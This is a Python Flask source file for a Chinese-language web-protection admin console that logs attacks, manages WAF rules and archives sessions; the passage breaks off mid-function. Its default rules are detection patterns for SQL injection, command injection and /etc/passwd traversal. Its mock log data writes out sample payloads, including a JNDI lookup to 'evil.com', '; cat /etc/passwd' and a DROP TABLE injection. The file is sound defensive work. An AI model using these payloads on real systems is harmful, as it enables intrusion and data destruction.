#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
望哨 简易管控中心
Flask + SQLite + Bootstrap 5
轻量无依赖，启动即可用
"""

import os
import sys
import json
import time
import random
import sqlite3
import hashlib
import logging
import threading
from datetime import datetime, timedelta
from functools import wraps
from flask import Flask, render_template, request, jsonify, session, redirect, url_for, g

# ============================================================================
# 配置
# ============================================================================
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DB_PATH = os.path.join(BASE_DIR, 'blueshield_admin.db')

# 默认管理员账号：源码中不再保存明文密码。
# 用户名非敏感信息保留默认 admin；密码仅从环境变量读取，或在首次建库时随机生成
# 并写入系统根目录《账号密码.txt》。已有数据库中的管理员不受影响（按库内哈希登录）。
DEFAULT_USERNAME = os.environ.get('BS_ADMIN_USER', 'admin')
DEFAULT_PASSWORD = os.environ.get('BS_ADMIN_PASSWORD', '')

# 监听地址：本机/桌面模式保持回环；容器部署用 WANGSAO_BIND_HOST=0.0.0.0
BIND_HOST = os.environ.get('WANGSAO_BIND_HOST', '127.0.0.1')
BIND_PORT = int(os.environ.get('WANGSAO_BIND_PORT', '5000'))

app = Flask(__name__)
app.secret_key = 'blueshield-admin-secret-key-' + hashlib.md5(str(time.time()).encode()).hexdigest()[:16]
app.config['SESSION_COOKIE_HTTPONLY'] = True
app.config['PERMANENT_SESSION_LIFETIME'] = timedelta(hours=8)

logging.basicConfig(level=logging.INFO, format='[%(asctime)s] [%(levelname)s] %(message)s')
logger = logging.getLogger('blueshield-admin')


# ============================================================================
# 数据库工具
# ============================================================================
def get_db():
    """获取数据库连接"""
    if 'db' not in g:
        g.db = sqlite3.connect(DB_PATH)
        g.db.row_factory = sqlite3.Row
        g.db.execute("PRAGMA journal_mode=WAL")
    return g.db


@app.teardown_appcontext
def close_db(exception):
    """关闭数据库连接"""
    db = g.pop('db', None)
    if db is not None:
        db.close()


def init_db():
    """初始化数据库表结构"""
    db = sqlite3.connect(DB_PATH)
    db.execute("PRAGMA journal_mode=WAL")

    # 用户表
    db.execute("""
        CREATE TABLE IF NOT EXISTS users (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            username TEXT UNIQUE NOT NULL,
            password_hash TEXT NOT NULL,
            role TEXT DEFAULT 'admin',
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            last_login TIMESTAMP
        )
    """)

    # 攻击日志表
    db.execute("""
        CREATE TABLE IF NOT EXISTS attack_logs (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            timestamp TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            layer TEXT NOT NULL,
            attack_type TEXT NOT NULL,
            source_ip TEXT NOT NULL,
            source_region TEXT DEFAULT '未知',
            target_url TEXT,
            payload TEXT,
            action TEXT DEFAULT 'blocked',
            rule_id INTEGER,
            severity TEXT DEFAULT 'medium'
        )
    """)

    # 防护规则表
    db.execute("""
        CREATE TABLE IF NOT EXISTS protection_rules (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            name TEXT NOT NULL,
            layer TEXT NOT NULL,
            rule_type TEXT NOT NULL,
            content TEXT NOT NULL,
            description TEXT,
            enabled INTEGER DEFAULT 1,
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            updated_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            hit_count INTEGER DEFAULT 0
        )
    """)

    # 系统状态表
    db.execute("""
        CREATE TABLE IF NOT EXISTS system_status (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            layer TEXT UNIQUE NOT NULL,
            status TEXT DEFAULT 'online',
            cpu_usage REAL DEFAULT 0,
            memory_usage REAL DEFAULT 0,
            disk_usage REAL DEFAULT 0,
            uptime_seconds INTEGER DEFAULT 0,
            last_heartbeat TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            version TEXT DEFAULT '1.0.0'
        )
    """)

    # 操作审计表
    db.execute("""
        CREATE TABLE IF NOT EXISTS audit_logs (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            timestamp TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            username TEXT,
            action TEXT NOT NULL,
            detail TEXT,
            ip_address TEXT
        )
    """)

    # 运行会话（历史归档）表：每次管控中心启动=一个运行会话；
    # 关闭时把本会话(base_log_id 之后新增)的攻击记录冻结为快照，便于以后回溯。
    db.execute("""
        CREATE TABLE IF NOT EXISTS protection_sessions (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            title TEXT,
            started_at TEXT,
            ended_at TEXT,
            base_log_id INTEGER DEFAULT 0,
            status TEXT DEFAULT 'running',
            note TEXT,
            total_attacks INTEGER DEFAULT 0,
            blocked_count INTEGER DEFAULT 0,
            type_dist_json TEXT,
            ip_dist_json TEXT,
            region_dist_json TEXT,
            layer_dist_json TEXT,
            severity_dist_json TEXT,
            events_json TEXT
        )
    """)

    db.commit()

    # 创建默认管理员（源码不含明文：已有库则沿用库内哈希；全新库才初始化）
    existed = db.execute(
        "SELECT 1 FROM users WHERE username=?", (DEFAULT_USERNAME,)
    ).fetchone()
    if not existed:
        import secrets as _secrets, string as _string
        _generated = False
        init_pwd = DEFAULT_PASSWORD
        if not init_pwd:
            # 全新部署且未通过环境变量给密码：随机生成，避免内置弱口令
            alphabet = _string.ascii_letters + _string.digits
            init_pwd = ''.join(_secrets.choice(alphabet) for _ in range(16))
            _generated = True
        password_hash = hashlib.sha256(init_pwd.encode()).hexdigest()
        db.execute(
            "INSERT OR IGNORE INTO users (username, password_hash, role) VALUES (?, ?, ?)",
            (DEFAULT_USERNAME, password_hash, 'admin')
        )
        if _generated:
            # 随机密码只写入系统根目录凭据文件，不在控制台/源码留存
            try:
                cred_path = os.path.join(os.path.dirname(BASE_DIR), '账号密码.txt')
                with open(cred_path, 'a', encoding='utf-8') as f:
                    f.write(
                        f"\n[管控中心初始密码·本次自动生成] 用户名 {DEFAULT_USERNAME} / 密码 {init_pwd}\n"
                    )
            except Exception:
                pass

    # 初始化系统状态
    for layer in ['L1', 'L2', 'L3']:
        db.execute(
            "INSERT OR IGNORE INTO system_status (layer, status, version) VALUES (?, ?, ?)",
            (layer, 'online', '1.0.0')
        )

    # 初始化默认防护规则
    default_rules = [
        ('SQL注入防护', 'L1', 'waf', "SecRule ARGS \"(union.*select|select.*from)\" \"deny,status:403\"", '拦截SQL注入攻击', 1),
        ('XSS防护', 'L1', 'waf', "SecRule ARGS \"<script.*?>\" \"deny,status:403\"", '拦截跨站脚本攻击', 1),
        ('命令注入防护', 'L1', 'waf', "SecRule ARGS \"(;|\\|\\||&&).*(cat|ls|id)\" \"deny,status:403\"", '拦截命令注入攻击', 1),
        ('目录遍历防护', 'L1', 'waf', "SecRule ARGS \"(\\.\\./|/etc/passwd)\" \"deny,status:403\"", '拦截目录遍历攻击', 1),
        ('文件上传防护', 'L1', 'waf', "SecRule FILES_NAMES \"\\.(php|jsp|asp)$\" \"deny,status:403\"", '拦截恶意文件上传', 1),
        ('404爆破拦截', 'L1', 'rate_limit', 'limit_req zone=burst_404 burst=20 nodelay', '单IP 10秒内404超过20次拉黑5分钟', 1),
        ('请求速率限制', 'L1', 'rate_limit', 'limit_req zone=req_limit_per_ip rate=10r/s', '单IP每秒10次请求限制', 1),
        ('系统调用白名单', 'L2', 'seccomp', '默认拒绝execve/fork/ptrace/memfd_create', '禁止危险系统调用', 1),
        ('网络隔离规则', 'L2', 'iptables', '默认拒绝，仅允许L1入站和L3出站', '强网络隔离', 1),
        ('Shell进程防护', 'L2', 'process', '检测bash/sh立即终止并告警', '禁止shell执行', 1),
        ('SQL注入拦截', 'L3', 'sql_filter', '拦截union/select/1=1等注入语法', '数据库层SQL注入防护', 1),
        ('危险操作拒绝', 'L3', 'sql_filter', '拒绝DROP/TRUNCATE/ALTER/GRANT', '禁止危险SQL操作', 1),
        ('敏感数据脱敏', 'L3', 'masking', 'password/phone/id_card自动脱敏', '敏感字段脱敏', 1),
        ('查询限流', 'L3', 'rate_limit', '单账号每分钟100次查询限制', '数据库查询限流', 1),
    ]

    for name, layer, rule_type, content, desc, enabled in default_rules:
        # 幂等：protection_rules 的 name/layer 无唯一约束，不能依赖 INSERT OR IGNORE，
        # 否则每次启动都会重复插入一套内置规则（规则数随重启不断翻倍）。先判存在再插。
        exists = db.execute(
            "SELECT 1 FROM protection_rules WHERE name=? AND layer=?",
            (name, layer)
        ).fetchone()
        if not exists:
            db.execute(
                "INSERT INTO protection_rules (name, layer, rule_type, content, description, enabled) VALUES (?, ?, ?, ?, ?, ?)",
                (name, layer, rule_type, content, desc, enabled)
            )

    db.commit()
    db.close()
    logger.info("数据库初始化完成")


def generate_mock_data():
    """生成模拟攻击日志数据（仅在数据库为空时）"""
    db = sqlite3.connect(DB_PATH)
    count = db.execute("SELECT COUNT(*) FROM attack_logs").fetchone()[0]
    if count > 0:
        db.close()
        return

    attack_types = [
        ('SQL注入', 'L1', 'high'),
        ('XSS跨站脚本', 'L1', 'medium'),
        ('命令注入', 'L1', 'high'),
        ('目录遍历', 'L1', 'medium'),
        ('文件上传漏洞', 'L1', 'high'),
        ('HTTP请求走私', 'L1', 'medium'),
        ('敏感路径扫描', 'L1', 'low'),
        ('暴力破解', 'L1', 'medium'),
        ('CC攻击', 'L1', 'high'),
        ('越权访问', 'L2', 'medium'),
        ('系统调用异常', 'L2', 'high'),
        ('Shell执行尝试', 'L2', 'critical'),
        ('数据库注入', 'L3', 'high'),
        ('批量导出尝试', 'L3', 'high'),
        ('未授权访问', 'L3', 'medium'),
    ]

    regions = ['北京', '上海', '广州', '深圳', '杭州', '成都', '武汉', '西安', '南京', '重庆',
               '美国', '俄罗斯', '日本', '韩国', '德国', '未知']

    now = datetime.now()
    mock_logs = []

    for i in range(500):
        attack_type, layer, severity = random.choice(attack_types)
        timestamp = now - timedelta(
            hours=random.randint(0, 23),
            minutes=random.randint(0, 59),
            seconds=random.randint(0, 59)
        )
        source_ip = f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,255)}"
        region = random.choice(regions)
        target_url = random.choice([
            '/api/users', '/api/login', '/api/orders', '/admin', '/index.php',
            '/api/products', '/search', '/upload', '/api/auth', '/.env'
        ])
        payload = random.choice([
            "' OR '1'='1", '<script>alert(1)</script>', '; cat /etc/passwd',
            '../../etc/passwd', '1 UNION SELECT username,password FROM users',
            '${jndi:ldap://evil.com}', 'admin\'--', '1; DROP TABLE users',
            '', 'normal request'
        ])
        action = random.choice(['blocked', 'blocked', 'blocked', 'logged', 'challenged'])

        mock_logs.append((
            timestamp.strftime('%Y-%m-%d %H:%M:%S'),
            layer, attack_type, source_ip, region, target_url, payload, action, severity
        ))

    # 按时间排序后插入
    mock_logs.sort(key=lambda x: x[0])
    db.executemany("""
        INSERT INTO attack_logs (timestamp, layer, attack_type, source_ip, source_region, target_url, payload, action, severity)
        VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)
    """, mock_logs)

    db.commit()
    db.close()
    logger.info(f"生成 {len(mock_logs)} 条模拟攻击日志")


# ============================================================================
# 运行会话（历史归档）
# ============================================================================
# 每个管控中心进程启动 = 一个“运行会话”。会话创建时记录当时 attack_logs 的最大 id
# 作为基线 base_log_id；本会话产生的攻击 = id 大于基线的记录（按自增 id 精确切分，
# 不依赖可能存在偏差的时间戳）。关闭系统时把这些记录冻结为 JSON 快照，以后随时回溯。
CURRENT_SESSION_ID = None
_MAX_EVENTS_IN_SNAPSHOT = 2000


def _now_str():
    return datetime.now().strftime('%Y-%m-%d %H:%M:%S')


def _session_stats(db, base_log_id):
    """统计 base_log_id 之后的攻击记录，返回 (统计字段dict, 截断说明)。"""
    rows = db.execute(
        "SELECT * FROM attack_logs WHERE id > ? ORDER BY id ASC", (base_log_id,)
    ).fetchall()
    events = [dict(r) for r in rows]

    def _dist(col, limit=None):
        q = (f"SELECT {col} AS k, COUNT(*) AS cnt FROM attack_logs "
             f"WHERE id > ? GROUP BY {col} ORDER BY cnt DESC")
        args = [base_log_id]
        if limit:
            q += " LIMIT ?"
            args.append(limit)
        out = []
        for r in db.execute(q, args).fetchall():
            key = r['k']
            if key is None or key == '':
                key = '未知'
            out.append({'name': key, 'count': r['cnt']})
        return out

    total = len(events)
    blocked = sum(1 for e in events if e.get('action') == 'blocked')

    truncated = ''
    frozen = events
    if total > _MAX_EVENTS_IN_SNAPSHOT:
        frozen = events[:_MAX_EVENTS_IN_SNAPSHOT]
        truncated = (f'明细超过 {_MAX_EVENTS_IN_SNAPSHOT} 条，快照仅保留前 '
                     f'{_MAX_EVENTS_IN_SNAPSHOT} 条，完整明细见“攻击日志”页。')

    stats = {
        'total_attacks': total,
        'blocked_count': blocked,
        'type_dist_json': json.dumps(_dist('attack_type', 15), ensure_ascii=False),
        'ip_dist_json': json.dumps(_dist('source_ip', 15), ensure_ascii=False),
        'region_dist_json': json.dumps(_dist('source_region', 15), ensure_ascii=False),
        'layer_dist_json': json.dumps(_dist('layer', 10), ensure_ascii=False),
        'severity_dist_json': json.dumps(_dist('severity', 10), ensure_ascii=False),
        'events_json': json.dumps(frozen, ensure_ascii=False),
    }
    return stats, truncated


def archive_session(db, session_id, note='', ended_at=None):
    """把指定会话从 running 归档为 archived（幂等：已归档则跳过）。"""
    sess = db.execute(
        "SELECT * FROM protection_sessions WHERE id=?", (session_id,)
    ).fetchone()
    if not sess or sess['status'] == 'archived':
        return False

    stats, truncated = _session_stats(db, sess['base_log_id'])
    full_note = (note or '') + truncated

    db.execute("""
        UPDATE protection_sessions SET
            status='archived', ended_at=?, note=?,
            total_attacks=?, blocked_count=?,
            type_dist_json=?, ip_dist_json=?, region_dist_json=?,
            layer_dist_json=?, severity_dist_json=?, events_json=?
        WHERE id=?
    """, (
        ended_at or _now_str(), full_note,
        stats['total_attacks'], stats['blocked_count'],
        stats['type_dist_json'], stats['ip_dist_json'], stats['region_dist_json'],
        stats['layer_dist_json'], stats['severity_dist_json'], stats['events_json'],
        session_id
    ))
    db.commit()
    return True


def finalize_stale_sessions(note='上次未正常关闭，启动时已自动补归档'):
    """启动时把所有残留的 running 会话收尾（崩溃/强杀等异常退出兜底）。"""
    db = sqlite3.connect(DB_PATH)
    db.row_factory = sqlite3.Row
    stale = db.execute(
        "SELECT id FROM protection_sessions WHERE status='running'"
    ).fetchall()
    for r in stale:
        archive_session(db, r['id'], note)
    db.close()
    return len(stale)


def start_run_session():
    """开始一个新的运行会话：先由调用方确保旧 running 已收尾。"""
    global CURRENT_SESSION_ID
    db = sqlite3.connect(DB_PATH)
    db.row_factory = sqlite3.Row
    base = db.execute("SELECT COALESCE(MAX(id),0) FROM attack_logs").fetchone()[0]
    title = '防护会话 ' + datetime.now().strftime('%Y-%m-%d %H:%M')
    cur = db.execute(
        "INSERT INTO protection_sessions (title, started_at, base_log_id, status) "
        "VALUES (?, ?, ?, 'running')",
        (title, _now_str(), base)
    )
    db.commit()
    CURRENT_SESSION_ID = cur.lastrowid
    db.close()
    return CURRENT_SESSION_ID


def archive_current_session(note=''):
    """归档当前会话（供关闭流程 / 接口调用）。"""
    global CURRENT_SESSION_ID
    db = sqlite3.connect(DB_PATH)
    db.row_factory = sqlite3.Row
    sid = CURRENT_SESSION_ID
    if sid is None:
        row = db.execute(
            "SELECT id FROM protection_sessions WHERE status='running' "
            "ORDER BY id DESC LIMIT 1"
        ).fetchone()
        sid = row['id'] if row else None
    ok = archive_session(db, sid, note) if sid else False
    db.close()
    return ok


# ============================================================================
# 登录认证装饰器
# ============================================================================
def login_required(f):
    """登录验证装饰器"""
    @wraps(f)
    def decorated_function(*args, **kwargs):
        if 'username' not in session:
            if request.is_json or request.path.startswith('/api/'):
                return jsonify({'code': 401, 'msg': '未登录'}), 401
            return redirect(url_for('login'))
        return f(*args, **kwargs)
    return decorated_function


def audit_log(action, detail=''):
    """记录操作审计日志"""
    try:
        db = get_db()
        db.execute(
            "INSERT INTO audit_logs (username, action, detail, ip_address) VALUES (?, ?, ?, ?)",
            (session.get('username', 'system'), action, detail, request.remote_addr)
        )
        db.commit()
    except Exception as e:
        logger.error(f"审计日志记录失败: {e}")


# ============================================================================
# 页面路由
# ============================================================================
@app.route('/')
@login_required
def index():
    """态势总览首页"""
    return render_template('index.html', username=session.get('username'))


@app.route('/logs')
@login_required
def logs_page():
    """攻击日志页面"""
    return render_template('logs.html', username=session.get('username'))


@app.route('/rules')
@login_required
def rules_page():
    """规则管理页面"""
    return render_template('rules.html', username=session.get('username'))


@app.route('/status')
@login_required
def status_page():
    """系统状态页面"""
    return render_template('status.html', username=session.get('username'))


@app.route('/history')
@login_required
def history_page():
    """历史会话页面"""
    return render_template('history.html', username=session.get('username'))


@app.route('/login', methods=['GET', 'POST'])
def login():
    """登录页面"""
    if request.method == 'POST':
        data = request.get_json() if request.is_json else request.form
        username = data.get('username', '').strip()
        password = data.get('password', '')

        if not username or not password:
            return jsonify({'code': 400, 'msg': '用户名和密码不能为空'})

        password_hash = hashlib.sha256(password.encode()).hexdigest()
        db = get_db()
        user = db.execute(
            "SELECT * FROM users WHERE username = ? AND password_hash = ?",
            (username, password_hash)
        ).fetchone()

        if user:
            session.permanent = True
            session['username'] = username
            session['user_id'] = user['id']
            session['login_time'] = datetime.now().strftime('%Y-%m-%d %H:%M:%S')

            db.execute(
                "UPDATE users SET last_login = ? WHERE id = ?",
                (datetime.now().strftime('%Y-%m-%d %H:%M:%S'), user['id'])
            )
            db.commit()

            audit_log('登录', f'用户 {username} 登录成功')
            return jsonify({'code': 200, 'msg': '登录成功'})
        else:
            audit_log('登录失败', f'用户 {username} 登录失败')
            return jsonify({'code': 401, 'msg': '用户名或密码错误'}), 401

    if 'username' in session:
        return redirect(url_for('index'))
    return render_template('login.html')


@app.route('/logout')
def logout():
    """退出登录"""
    username = session.get('username')
    audit_log('退出登录', f'用户 {username} 退出登录')
    session.clear()
    return redirect(url_for('login'))


# ============================================================================
# API 接口 - 态势总览
# ============================================================================
@app.route('/api/overview')
@login_required
def api_overview():
    """获取态势总览数据"""
    db = get_db()
    today = datetime.now().strftime('%Y-%m-%d')

    # 今日攻击总数
    today_attacks = db.execute(
        "SELECT COUNT(*) as cnt FROM attack_logs WHERE date(timestamp) = ?",
        (today,)
    ).fetchone()['cnt']

    # 总攻击数
    total_attacks = db.execute("SELECT COUNT(*) as cnt FROM attack_logs").fetchone()['cnt']

    # 攻击类型分布
    attack_types = db.execute("""
        SELECT attack_type, COUNT(*) as cnt
        FROM attack_logs
        WHERE date(timestamp) = ?
        GROUP BY attack_type
        ORDER BY cnt DESC
        LIMIT 10
    """, (today,)).fetchall()

    # 源IP地域Top10
    top_regions = db.execute("""
        SELECT source_region, COUNT(*) as cnt
        FROM attack_logs
        WHERE date(timestamp) = ?
        GROUP BY source_region
        ORDER BY cnt DESC
        LIMIT 10
    """, (today,)).fetchall()

    # 各层攻击数
    layer_attacks = db.execute("""
        SELECT layer, COUNT(*) as cnt
        FROM attack_logs
        WHERE date(timestamp) = ?
        GROUP BY layer
    """, (today,)).fetchall()

    # 系统状态
    system_status = db.execute("SELECT * FROM system_status").fetchall()

    # 模拟系统资源使用率
    resource_usage = {
        'cpu': round(random.uniform(15, 45), 1),
        'memory': round(random.uniform(30, 65), 1),
        'disk': round(random.uniform(20, 50), 1),
        'network_in': round(random.uniform(5, 50), 1),
        'network_out': round(random.uniform(3, 30), 1)
    }

    # 最近24小时攻击趋势（每小时）
    hourly_trend = []
    for i in range(23, -1, -1):
        hour_time = (datetime.now() - timedelta(hours=i)).strftime('%Y-%m-%d %H:00')
        next_hour = (datetime.now() - timedelta(hours=i-1)).strftime('%Y-%m-%d %H:00')
        cnt = db.execute("""
            SELECT COUNT(*) as cnt FROM attack_logs
            WHERE timestamp >= ? AND timestamp < ?
        """, (hour_time, next_hour)).fetchone()['cnt']
        hourly_trend.append({'hour': hour_time.split(' ')[1], 'count': cnt})

    return jsonify({
        'code': 200,
        'data': {
            'today_attacks': today_attacks,
            'total_attacks': total_attacks,
            'attack_types': [dict(r) for r in attack_types],
            'top_regions': [dict(r) for r in top_regions],
            'layer_attacks': [dict(r) for r in layer_attacks],
            'system_status': [dict(r) for r in system_status],
            'resource_usage': resource_usage,
            'hourly_trend': hourly_trend
        }
    })


# ============================================================================
# API 接口 - 攻击日志
# ============================================================================
@app.route('/api/logs')
@login_required
def api_logs():
    """获取攻击日志列表（分页+筛选）"""
    page = request.args.get('page', 1, type=int)
    size = request.args.get('size', 20, type=int)
    layer = request.args.get('layer', '').strip()
    attack_type = request.args.get('attack_type', '').strip()
    start_time = request.args.get('start_time', '').strip()
    end_time = request.args.get('end_time', '').strip()
    search_ip = request.args.get('search', '').strip()

    db = get_db()
    query = "SELECT * FROM attack_logs WHERE 1=1"
    params = []

    if layer:
        query += " AND layer = ?"
        params.append(layer)
    if attack_type:
        query += " AND attack_type LIKE ?"
        params.append(f'%{attack_type}%')
    if start_time:
        query += " AND timestamp >= ?"
        params.append(start_time)
    if end_time:
        query += " AND timestamp <= ?"
        params.append(end_time)
    if search_ip:
        query += " AND source_ip LIKE ?"
        params.append(f'%{search_ip}%')

    total = db.execute(query.replace('SELECT *', 'SELECT COUNT(*)'), params).fetchone()[0]

    query += " ORDER BY timestamp DESC LIMIT ? OFFSET ?"
    params.extend([size, (page - 1) * size])

    logs = db.execute(query, params).fetchall()

    return jsonify({
        'code': 200,
        'data': {
            'list': [dict(r) for r in logs],
            'total': total,
            'page': page,
            'size': size
        }
    })


@app.route('/api/logs/<int:log_id>')
@login_required
def api_log_detail(log_id):
    """获取攻击日志详情"""
    db = get_db()
    log = db.execute("SELECT * FROM attack_logs WHERE id = ?", (log_id,)).fetchone()
    if not log:
        return jsonify({'code': 404, 'msg': '日志不存在'}), 404
    return jsonify({'code': 200, 'data': dict(log)})


@app.route('/api/logs/stats')
@login_required
def api_logs_stats():
    """获取日志统计数据"""
    db = get_db()
    today = datetime.now().strftime('%Y-%m-%d')

    stats = {
        'today_total': db.execute("SELECT COUNT(*) FROM attack_logs WHERE date(timestamp)=?", (today,)).fetchone()[0],
        'blocked': db.execute("SELECT COUNT(*) FROM attack_logs WHERE action='blocked' AND date(timestamp)=?", (today,)).fetchone()[0],
        'logged': db.execute("SELECT COUNT(*) FROM attack_logs WHERE action='logged' AND date(timestamp)=?", (today,)).fetchone()[0],
        'high_severity': db.execute("SELECT COUNT(*) FROM attack_logs WHERE severity IN ('high','critical') AND date(timestamp)=?", (today,)).fetchone()[0],
    }
    return jsonify({'code': 200, 'data': stats})


# ============================================================================
# API 接口 - 规则管理
# ============================================================================
@app.route('/api/rules')
@login_required
def api_rules():
    """获取防护规则列表"""
    layer = request.args.get('layer', '').strip()
    enabled = request.args.get('enabled', '').strip()

    db = get_db()
    query = "SELECT * FROM protection_rules WHERE 1=1"
    params = []

    if layer:
        query += " AND layer = ?"
        params.append(layer)
    if enabled:
        query += " AND enabled = ?"
        params.append(1 if enabled == 'true' else 0)

    query += " ORDER BY layer, id"
    rules = db.execute(query, params).fetchall()

    return jsonify({
        'code': 200,
        'data': [dict(r) for r in rules]
    })


@app.route('/api/rules', methods=['POST'])
@login_required
def api_add_rule():
    """添加自定义规则"""
    data = request.get_json()
    name = data.get('name', '').strip()
    layer = data.get('layer', '').strip()
    rule_type = data.get('rule_type', '').strip()
    content = data.get('content', '').strip()
    description = data.get('description', '').strip()

    if not all([name, layer, rule_type, content]):
        return jsonify({'code': 400, 'msg': '缺少必填字段'})

    if layer not in ['L1', 'L2', 'L3']:
        return jsonify({'code': 400, 'msg': '无效的层级'})

    db = get_db()
    cursor = db.execute("""
        INSERT INTO protection_rules (name, layer, rule_type, content, description, enabled)
        VALUES (?, ?, ?, ?, ?, 1)
    """, (name, layer, rule_type, content, description))
    db.commit()

    audit_log('添加规则', f'添加规则: {name} ({layer})')
    return jsonify({'code': 200, 'msg': '规则添加成功', 'data': {'id': cursor.lastrowid}})


@app.route('/api/rules/<int:rule_id>/toggle', methods=['POST'])
@login_required
def api_toggle_rule(rule_id):
    """启用/禁用规则"""
    db = get_db()
    rule = db.execute("SELECT * FROM protection_rules WHERE id = ?", (rule_id,)).fetchone()
    if not rule:
        return jsonify({'code': 404, 'msg': '规则不存在'}), 404

    new_status = 0 if rule['enabled'] else 1
    db.execute("""
        UPDATE protection_rules SET enabled = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?
    """, (new_status, rule_id))
    db.commit()

    status_text = '启用' if new_status else '禁用'
    audit_log('规则状态变更', f'{status_text}规则: {rule["name"]}')
    return jsonify({'code': 200, 'msg': f'规则已{status_text}', 'data': {'enabled': new_status}})


@app.route('/api/rules/<int:rule_id>', methods=['DELETE'])
@login_required
def api_delete_rule(rule_id):
    """删除规则"""
    db = get_db()
    rule = db.execute("SELECT * FROM protection_rules WHERE id = ?", (rule_id,)).fetchone()
    if not rule:
        return jsonify({'code': 404, 'msg': '规则不存在'}), 404

    db.execute("DELETE FROM protection_rules WHERE id = ?", (rule_id,))
    db.commit()

    audit_log('删除规则', f'删除规则: {rule["name"]}')
    return jsonify({'code': 200, 'msg': '规则已删除'})


# ============================================================================
# API 接口 - 系统状态
# ============================================================================
@app.route('/api/system/status')
@login_required
def api_system_status():
    """获取系统状态"""
    db = get_db()

    # 更新模拟心跳数据
    for layer in ['L1', 'L2', 'L3']:
        db.execute("""
            UPDATE system_status
            SET cpu_usage = ?, memory_usage = ?, disk_usage = ?,
                uptime_seconds = uptime_seconds + 5,
                last_heartbeat = CURRENT_TIMESTAMP
            WHERE layer = ?
        """, (
            round(random.uniform(10, 50), 1),
            round(random.uniform(25, 70), 1),
            round(random.uniform(20, 55), 1),
            layer
        ))
    db.commit()

    status = db.execute("SELECT * FROM system_status ORDER BY layer").fetchall()
    return jsonify({'code': 200, 'data': [dict(r) for r in status]})


@app.route('/api/system/restart/<layer>', methods=['POST'])
@login_required
def api_restart_layer(layer):
    """重启指定层级服务"""
    if layer not in ['L1', 'L2', 'L3']:
        return jsonify({'code': 400, 'msg': '无效的层级'})

    db = get_db()
    db.execute("""
        UPDATE system_status
        SET status = 'restarting', uptime_seconds = 0, last_heartbeat = CURRENT_TIMESTAMP
        WHERE layer = ?
    """, (layer,))
    db.commit()

    audit_log('重启服务', f'重启 {layer} 层服务')

    # 模拟重启过程
    time.sleep(2)

    db.execute("""
        UPDATE system_status
        SET status = 'online', last_heartbeat = CURRENT_TIMESTAMP
        WHERE layer = ?
    """, (layer,))
    db.commit()

    return jsonify({'code': 200, 'msg': f'{layer} 层服务已重启'})


@app.route('/api/system/logs/<layer>')
@login_required
def api_layer_logs(layer):
    """获取指定层级实时日志"""
    if layer not in ['L1', 'L2', 'L3']:
        return jsonify({'code': 400, 'msg': '无效的层级'})

    # 模拟实时日志
    log_messages = {
        'L1': [
            '[INFO] Nginx worker process started',
            '[INFO] ModSecurity v3.0.12 initialized',
            '[INFO] CRS 3.3.4 rules loaded (180 rules)',
            '[WARN] Rate limit triggered for IP 192.168.1.100',
            '[INFO] Request blocked: SQL injection detected',
            '[INFO] Health check passed',
            '[WARN] Suspicious User-Agent: sqlmap/1.5',
            '[INFO] SSL handshake completed',
            '[INFO] Static file cache hit: /static/js/app.js',
            '[WARN] 404 burst detected, IP added to blacklist',
        ],
        'L2': [
            '[INFO] Container started, applying seccomp profile',
            '[INFO] AppArmor profile loaded: blueshield-l2',
            '[INFO] iptables rules applied (default DROP)',
            '[INFO] Business process started: python3 app.py',
            '[WARN] Blocked execve syscall from PID 1234',
            '[INFO] Health check: /health returned 200',
            '[WARN] Shell process detected and terminated',
            '[INFO] Database connection pool initialized',
            '[INFO] Request processed in 23ms',
            '[WARN] High memory usage: 78%',
        ],
        'L3': [
            '[INFO] MySQL 8.0 started',
            '[INFO] ProxySQL 2.5.5 initialized',
            '[INFO] Query rules loaded (50 rules)',
            '[INFO] Masking rules applied (15 field types)',
            '[WARN] SQL injection attempt blocked: UNION SELECT',
            '[INFO] Connection from app_user@10.0.0.5',
            '[WARN] Slow query detected: 2.3s',
            '[INFO] Audit log written to /var/log/mysql/audit.log',
            '[WARN] Query rate limit: 100/min reached',
            '[INFO] Sensitive data masked: phone, id_card',
        ]
    }

    logs = []
    now = datetime.now()
    for i, msg in enumerate(random.sample(log_messages[layer], min(10, len(log_messages[layer])))):
        timestamp = (now - timedelta(seconds=i * random.randint(1, 5))).strftime('%Y-%m-%d %H:%M:%S')
        logs.append({'timestamp': timestamp, 'message': msg})

    return jsonify({'code': 200, 'data': logs})


# ============================================================================
# API 接口 - 审计日志
# ============================================================================
@app.route('/api/audit')
@login_required
def api_audit_logs():
    """获取操作审计日志"""
    db = get_db()
    logs = db.execute("SELECT * FROM audit_logs ORDER BY timestamp DESC LIMIT 100").fetchall()
    return jsonify({'code': 200, 'data': [dict(r) for r in logs]})


# ============================================================================
# API 接口 - 历史会话
# ============================================================================
@app.route('/api/history')
@login_required
def api_history_list():
    """获取全部运行会话（含当前 running 与已归档），按时间倒序。"""
    db = get_db()
    rows = db.execute("""
        SELECT id, title, started_at, ended_at, status, note,
               total_attacks, blocked_count
        FROM protection_sessions ORDER BY id DESC
    """).fetchall()
    return jsonify({'code': 200, 'data': [dict(r) for r in rows]})


@app.route('/api/history/<int:sid>')
@login_required
def api_history_detail(sid):
    """获取某次会话的完整快照（分布 + 攻击明细）。"""
    db = get_db()
    sess = db.execute(
        "SELECT * FROM protection_sessions WHERE id=?", (sid,)
    ).fetchone()
    if not sess:
        return jsonify({'code': 404, 'msg': '会话不存在'}), 404

    def _loads(s):
        try:
            return json.loads(s) if s else []
        except Exception:
            return []

    # running 会话给“实时”数据，archived 给冻结快照
    if sess['status'] == 'running':
        stats, _ = _session_stats(db, sess['base_log_id'])
        return jsonify({'code': 200, 'data': {
            'id': sess['id'], 'title': sess['title'],
